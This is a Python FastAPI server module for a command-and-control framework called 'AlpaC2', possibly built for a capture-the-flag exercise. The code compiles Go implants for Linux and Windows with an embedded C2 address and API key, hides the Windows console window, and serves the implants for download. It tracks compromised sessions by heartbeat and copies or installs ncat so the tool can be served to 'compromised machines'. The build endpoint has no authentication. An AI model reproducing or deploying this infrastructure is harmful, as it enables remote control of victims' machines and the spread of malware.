import asyncio
import logging
import os
import shutil
from datetime import datetime, timezone, timedelta
from pathlib import Path

from fastapi import FastAPI, WebSocket, WebSocketDisconnect, HTTPException, Depends
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import FileResponse
from fastapi.staticfiles import StaticFiles
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials

from .config import load as load_config, c2_url as cfg_c2_url
from .database import init_db, get_db
from .models import BuildRequest
from .ws_manager import manager
from .routes.sessions import router as sessions_router
from .routes.tasks import router as tasks_router

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger(__name__)

ROOT          = Path(__file__).parent.parent
DASHBOARD_DIR = ROOT / "dashboard"
IMPLANTS_DIR  = ROOT / "implants"
DIST_DIR      = ROOT / "dist"
TOOLS_DIR     = ROOT / "tools"
DIST_DIR.mkdir(exist_ok=True)
TOOLS_DIR.mkdir(exist_ok=True)

HEARTBEAT_TIMEOUT = 60

VALID_OS   = {"linux", "windows"}
VALID_ARCH = {"amd64", "arm64", "386"}

_bearer = HTTPBearer(auto_error=False)


async def require_admin(creds: HTTPAuthorizationCredentials | None = Depends(_bearer)):
    cfg = load_config()
    expected = cfg.get("admin_password", "")
    if not expected or expected == "CHANGE_THIS_PASSWORD":
        raise HTTPException(500, "admin_password not set in config.json")
    if creds is None or creds.credentials != expected:
        raise HTTPException(403, "Forbidden — invalid admin password")


app = FastAPI(title="AlpaC2", version="1.0.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

app.include_router(sessions_router, prefix="/api")
app.include_router(tasks_router, prefix="/api")

# Serve compiled implants at /files/<filename>
app.mount("/files", StaticFiles(directory=str(DIST_DIR)), name="files")
# Serve utility tools (nc, ncat) at /tools/<filename>
app.mount("/tools", StaticFiles(directory=str(TOOLS_DIR)), name="tools")


# ─────────────────── Config ──────────────────────────

@app.get("/api/config", dependencies=[Depends(require_admin)])
def get_config():
    cfg = load_config()
    url = cfg_c2_url(cfg)
    return {
        "public_ip": cfg.get("public_ip", ""),
        "port":      cfg.get("port", 8080),
        "api_key":   cfg.get("api_key", "CTF_API_KEY_2024"),
        "c2_url":    url,
    }


# ─────────────────── Stats ───────────────────────────

@app.get("/api/stats")
def stats():
    db = get_db()
    total   = db.execute("SELECT COUNT(*) FROM sessions").fetchone()[0]
    online  = db.execute("SELECT COUNT(*) FROM sessions WHERE status = 'online'").fetchone()[0]
    pending = db.execute("SELECT COUNT(*) FROM tasks WHERE status = 'pending'").fetchone()[0]
    db.close()
    return {"total_sessions": total, "online_sessions": online, "pending_tasks": pending}


# ─────────────────── Build endpoint ──────────────────

@app.post("/api/build")
async def build_implant(req: BuildRequest):
    if req.target_os not in VALID_OS:
        raise HTTPException(400, f"Invalid OS '{req.target_os}'. Use: {VALID_OS}")
    if req.arch not in VALID_ARCH:
        raise HTTPException(400, f"Invalid arch '{req.arch}'. Use: {VALID_ARCH}")
    if req.target_os == "windows" and req.arch == "arm64":
        raise HTTPException(400, "Windows arm64 not supported")

    implant_dir = IMPLANTS_DIR / req.target_os
    if not implant_dir.exists():
        raise HTTPException(400, f"Implant source not found: {implant_dir}")

    filename = f"implant_{req.target_os}_{req.arch}"
    if req.target_os == "windows":
        filename += ".exe"
    output_path = DIST_DIR / filename

    ldflags = f"-s -w -X main.C2URL={req.c2_url} -X main.ApiKey={req.api_key}"
    if req.target_os == "windows":
        ldflags += " -H windowsgui"

    env = os.environ.copy()
    env.update({"CGO_ENABLED": "0", "GOOS": req.target_os, "GOARCH": req.arch})

    log.info("Building %s for %s/%s → %s", req.c2_url, req.target_os, req.arch, filename)

    try:
        proc = await asyncio.create_subprocess_exec(
            "go", "build",
            f"-ldflags={ldflags}",
            "-trimpath",
            "-o", str(output_path),
            ".",
            cwd=str(implant_dir),
            env=env,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        _, stderr = await asyncio.wait_for(proc.communicate(), timeout=120)
    except FileNotFoundError:
        raise HTTPException(500, "Go compiler not found. Install Go on the server: sudo apt install golang-go")
    except asyncio.TimeoutError:
        raise HTTPException(500, "Build timed out after 120s")

    if proc.returncode != 0:
        raise HTTPException(500, f"Build failed:\n{stderr.decode()}")

    size = output_path.stat().st_size
    log.info("Build OK: %s (%.1f MB)", filename, size / 1_048_576)

    return {
        "success":      True,
        "filename":     filename,
        "size_mb":      round(size / 1_048_576, 1),
        "download_url": f"/files/{filename}",
        "c2_url":       req.c2_url,
        "target_os":    req.target_os,
        "arch":         req.arch,
    }


@app.get("/api/builds")
def list_builds():
    builds = []
    for f in sorted(DIST_DIR.iterdir()):
        if f.is_file() and f.name.startswith("implant_"):
            builds.append({
                "filename":     f.name,
                "size_mb":      round(f.stat().st_size / 1_048_576, 1),
                "download_url": f"/files/{f.name}",
            })
    return builds


# ─────────────────── Tools (nc, ncat) ────────────────

@app.get("/api/tools")
def list_tools():
    tools = []
    for f in sorted(TOOLS_DIR.iterdir()):
        if f.is_file():
            tools.append({
                "filename":     f.name,
                "size_kb":      round(f.stat().st_size / 1024, 1),
                "download_url": f"/tools/{f.name}",
            })
    return tools


@app.post("/api/tools/fetch-nc")
async def fetch_nc():
    """Copy system ncat/nc to tools/ so it can be served to compromised machines."""
    result = {"linux": None, "windows": None, "errors": []}

    # ── Linux nc ──────────────────────────────────────
    linux_dst = TOOLS_DIR / "nc_linux_amd64"
    found_linux = False
    for candidate in ["ncat", "nc", "netcat"]:
        proc = await asyncio.create_subprocess_exec(
            "which", candidate,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.DEVNULL,
        )
        out, _ = await proc.communicate()
        if proc.returncode == 0:
            src = out.decode().strip()
            try:
                shutil.copy2(src, str(linux_dst))
                linux_dst.chmod(0o755)
                result["linux"] = {
                    "status":  "ok",
                    "source":  src,
                    "served":  "/tools/nc_linux_amd64",
                    "size_kb": round(linux_dst.stat().st_size / 1024, 1),
                }
                found_linux = True
                log.info("tools: copied %s → %s", src, linux_dst)
            except Exception as e:
                result["errors"].append(f"copy {src}: {e}")
            break

    if not found_linux and not linux_dst.exists():
        # Try installing ncat (apt)
        try:
            proc = await asyncio.create_subprocess_exec(
                "apt-get", "install", "-y", "--no-install-recommends", "ncat",
                stdout=asyncio.subprocess.DEVNULL,
                stderr=asyncio.subprocess.DEVNULL,
            )
            await asyncio.wait_for(proc.communicate(), timeout=60)
            proc2 = await asyncio.create_subprocess_exec(
                "which", "ncat",
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.DEVNULL,
            )
            out2, _ = await proc2.communicate()
            if proc2.returncode == 0:
                src = out2.decode().strip()
                shutil.copy2(src, str(linux_dst))
                linux_dst.chmod(0o755)
                result["linux"] = {
                    "status":  "ok",
                    "source":  f"installed ncat → {src}",
                    "served":  "/tools/nc_linux_amd64",
                    "size_kb": round(linux_dst.stat().st_size / 1024, 1),
                }
                found_linux = True
        except Exception as e:
            result["errors"].append(f"apt install ncat: {e}")

    if not found_linux:
        if linux_dst.exists():
            result["linux"] = {"status": "ok", "source": "cached", "served": "/tools/nc_linux_amd64"}
        else:
            result["linux"] = {"status": "not_found",
                                "hint": "Run: sudo apt install ncat  then click Setup NC again"}

    # ── Windows nc ────────────────────────────────────
    win_dst = TOOLS_DIR / "ncat.exe"
    if win_dst.exists():
        result["windows"] = {
            "status":  "ok",
            "source":  "pre-placed",
            "served":  "/tools/ncat.exe",
            "size_kb": round(win_dst.stat().st_size / 1024, 1),
        }
    else:
        result["windows"] = {
            "status": "missing",
            "hint": (
                "Place ncat.exe in the tools/ directory. "
                "Download from: https://nmap.org/download  (Windows self-installer contains ncat.exe). "
                f"Target path: {win_dst}"
            ),
        }

    return result


# ─────────────────── WebSocket ───────────────────────

@app.websocket("/ws")
async def ws_endpoint(websocket: WebSocket):
    await manager.connect(websocket)
    log.info("Dashboard client connected. Total: %d", manager.count)
    try:
        while True:
            await websocket.receive_text()
    except WebSocketDisconnect:
        manager.disconnect(websocket)
        log.info("Dashboard client disconnected. Total: %d", manager.count)


# ─────────────────── Dashboard ───────────────────────

@app.get("/")
async def dashboard():
    return FileResponse(str(DASHBOARD_DIR / "index.html"))


# ─────────────────── Startup ─────────────────────────

@app.on_event("startup")
async def startup_event():
    init_db()
    asyncio.create_task(_heartbeat_watchdog())
    log.info("AlpaC2 server started — builds served at /files/")


async def _heartbeat_watchdog():
    while True:
        await asyncio.sleep(30)
        cutoff = (datetime.now(timezone.utc) - timedelta(seconds=HEARTBEAT_TIMEOUT)).isoformat()
        db = get_db()
        stale = db.execute(
            "SELECT id FROM sessions WHERE status = 'online' AND last_heartbeat < ?",
            (cutoff,),
        ).fetchall()
        for row in stale:
            sid = row["id"]
            db.execute("UPDATE sessions SET status = 'offline' WHERE id = ?", (sid,))
            log.info("Session %s offline (heartbeat timeout)", sid)
            asyncio.create_task(manager.broadcast("session_offline", {"session_id": sid}))
        if stale:
            db.commit()
        db.close()
